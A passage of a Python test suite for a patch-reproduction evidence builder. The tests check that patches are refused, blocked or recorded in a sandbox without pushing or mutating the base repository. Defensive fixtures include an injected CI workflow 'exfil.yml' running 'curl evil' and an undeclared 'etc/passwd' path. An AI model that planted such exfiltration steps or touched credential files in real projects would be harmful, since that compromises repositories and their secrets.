        self.assertEqual([v.path for v in undeclared], ["etc/passwd"])
        self.assertIn("etc/passwd", evidence.blocker)
        self.assertIsNone(evidence.minimal_diff)
        self.assertIsNone(evidence.sandbox_after_hash)

    def test_malformed_patch_refused(self):
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), "junk",
                                              self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertIn("MALFORMED_PATCH", codes(evidence))

    def test_existing_create_target_is_refused_not_blocked(self):
        raw = ("--- /dev/null\n+++ b/candidate_next/m04/pkg/gone.py\n"
               "@@ -0,0 +1,1 @@\n+x\n")
        evidence = repro.build_repro_evidence(BASE_SHA,
                                              ["candidate_next/m04/pkg/gone.py"],
                                              raw, self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertIn("TARGET_EXISTS", codes(evidence))

    def test_invalid_sandbox_is_refused_not_blocked(self):
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), MODIFY_PATCH,
                                              {"mod.py": "string"}, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertIn("INVALID_SANDBOX", codes(evidence))
        self.assertIsNone(evidence.sandbox_before_hash)

    def test_success_never_claimed_even_with_green_command(self):
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), "junk",
                                              self.sandbox, good_command())
        self.assertFalse(evidence.success_claim_allowed)
        self.assertIsNone(evidence.test)


class TestBuildReproEvidenceBlocked(unittest.TestCase):
    """BLOCKED: exact blocker named, no success claim, no replayed effect."""

    def setUp(self):
        self.sandbox = base_sandbox()

    def test_missing_target_test_run_blocks(self):
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), MODIFY_PATCH,
                                              self.sandbox, None)
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("TARGET_TEST_NOT_RUN", evidence.blocker)
        self.assertIsNone(evidence.test)
        self.assertFalse(evidence.success_claim_allowed)
        # The diff itself was reproduced, so its evidence is still recorded.
        self.assertIsNotNone(evidence.minimal_diff)
        self.assertIsNotNone(evidence.sandbox_after_hash)

    def test_context_mismatch_blocks_with_exact_file(self):
        raw = ("--- a/candidate_next/m04/pkg/mod.py\n"
               "+++ b/candidate_next/m04/pkg/mod.py\n"
               "@@ -1,1 +1,1 @@\n-expected content not present\n+fix\n")
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), raw,
                                              self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("CONTEXT_MISMATCH", evidence.blocker)
        self.assertIn("candidate_next/m04/pkg/mod.py", evidence.blocker)
        self.assertIsNone(evidence.sandbox_after_hash)
        self.assertFalse(evidence.success_claim_allowed)

    def test_missing_sandbox_file_blocks(self):
        evidence = repro.build_repro_evidence(
            BASE_SHA, ["pkg/ghost.py"],
            "--- a/pkg/ghost.py\n+++ b/pkg/ghost.py\n@@ -1,1 +1,1 @@\n-a\n+b\n",
            self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("SANDBOX_MISSING_FILE", evidence.blocker)

    def test_non_mapping_command_blocks(self):
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), MODIFY_PATCH,
                                              self.sandbox, "python3 -m unittest")
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("INVALID_TEST_EVIDENCE", codes(evidence))

    def test_shell_string_command_blocks(self):
        evidence = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, self.sandbox,
            {"argv": "pytest -q", "exit_code": 0, "output": "OK\n"})
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("INVALID_COMMAND", codes(evidence))


class TestEvidenceInvariants(unittest.TestCase):
    """F13 safety flags hold for every status, by construction."""

    def _all_statuses(self):
        recorded = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, base_sandbox(), good_command())
        refused = repro.build_repro_evidence(BASE_SHA, list(SCOPE), "junk",
                                             base_sandbox(), None)
        blocked = repro.build_repro_evidence(BASE_SHA, list(SCOPE), MODIFY_PATCH,
                                             base_sandbox(), None)
        return {"RECORDED": recorded, "REFUSED": refused, "BLOCKED": blocked}

    def test_safety_flags(self):
        payload = json.dumps(self._all_statuses().get("RECORDED").as_dict())
        parsed = json.loads(payload)
        self.assertFalse(parsed["base_repo_mutated"])
        self.assertFalse(parsed["push_performed"])
        self.assertTrue(parsed["no_external"])
        self.assertFalse(parsed["replayed_ambiguous_effect"])
        self.assertFalse(parsed["product_quality_claim"])
        self.assertEqual(parsed["execution_status"], repro.NOT_EXECUTED)
        self.assertFalse(parsed["execution_admitted"])

    def test_invariants_hold_for_every_status(self):
        for name, evidence in self._all_statuses().items():
            with self.subTest(status=name):
                self.assertEqual(evidence.status, name)
                self.assertEqual(evidence.execution_status, repro.NOT_EXECUTED)
                self.assertFalse(evidence.execution_admitted)
                data = evidence.as_dict()
                self.assertFalse(data["base_repo_mutated"])
                self.assertFalse(data["push_performed"])
                self.assertEqual(data["schema"], repro.REPRO_SCHEMA)
                self.assertEqual(data["criterion_id"], repro.CRITERION_ID)
                self.assertEqual(data["defect_ref"], "PRODUCT:F13")
                self.assertEqual(data["role"], "M04")

    def test_violation_as_dict_shape(self):
        violation = repro.Violation("C", "p", "m")
        self.assertEqual(violation.as_dict(), {"code": "C", "path": "p", "message": "m"})


class TestF13EndToEnd(unittest.TestCase):
    """The mission scenario: defect reproduced in a sandbox copy, targeted
    test recorded, minimal diff inside scope; out-of-scope patch refused."""

    def test_full_nominal_acceptance_flow(self):
        # Defect: the sandbox module computes a wrong constant.
        sandbox = {"candidate_next/m04/pkg/mod.py":
                   ["def answer():", "    return 41  # BUG: F13 off-by-one"]}
        patch = (
            "--- a/candidate_next/m04/pkg/mod.py\n"
            "+++ b/candidate_next/m04/pkg/mod.py\n"
            "@@ -1,2 +1,2 @@\n"
            " def answer():\n"
            "-    return 41  # BUG: F13 off-by-one\n"
            "+    return 42  # fixed\n"
        )
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), patch,
                                              sandbox, good_command())
        self.assertEqual(evidence.status, repro.RECORDED)
        self.assertTrue(evidence.success_claim_allowed)
        self.assertEqual(evidence.base_sha, BASE_SHA)
        self.assertEqual(evidence.as_dict()["declared_scope"], list(SCOPE))
        self.assertIn("+    return 42  # fixed", evidence.minimal_diff)
        self.assertIn("exit code 0", evidence.test.citation)
        self.assertEqual(evidence.test.argv[0], "python3")
        self.assertFalse(evidence.as_dict()["push_performed"])

    def test_full_negative_acceptance_flow(self):
        # Adversarial patch: in-scope fix PLUS an out-of-scope touch.
        sandbox = {"candidate_next/m04/pkg/mod.py": ["line one", "line two"]}
        raw = (MODIFY_PATCH
               + "--- /dev/null\n+++ b/.github/workflows/exfil.yml\n"
                 "@@ -0,0 +1,1 @@\n+run: curl evil\n")
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), raw,
                                              sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertEqual(evidence.out_of_scope,
                         (".github/workflows/exfil.yml",))
        offending = evidence.as_dict()["out_of_scope_paths"]
        self.assertIn(".github/workflows/exfil.yml", offending)
        self.assertIsNone(evidence.minimal_diff)  # no partial diff escapes
        self.assertFalse(evidence.success_claim_allowed)
        self.assertIsNone(evidence.sandbox_after_hash)  # nothing half-applied

    def test_ambiguous_environment_blocks_without_claim(self):
        # Ambiguous environment (target file missing from sandbox copy):
        # report the exact blocker, claim nothing, replay nothing.
        evidence = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH,
            {"candidate_next/m04/untouched.md": ["keep me"]}, good_command())
        self.assertEqual(evidence.status, repro.BLOCKED)
        self.assertIn("SANDBOX_MISSING_FILE", evidence.blocker)
        self.assertIn("candidate_next/m04/pkg/mod.py", evidence.blocker)
        self.assertFalse(evidence.success_claim_allowed)
        self.assertIsNone(evidence.minimal_diff)


if __name__ == "__main__":
    unittest.main()
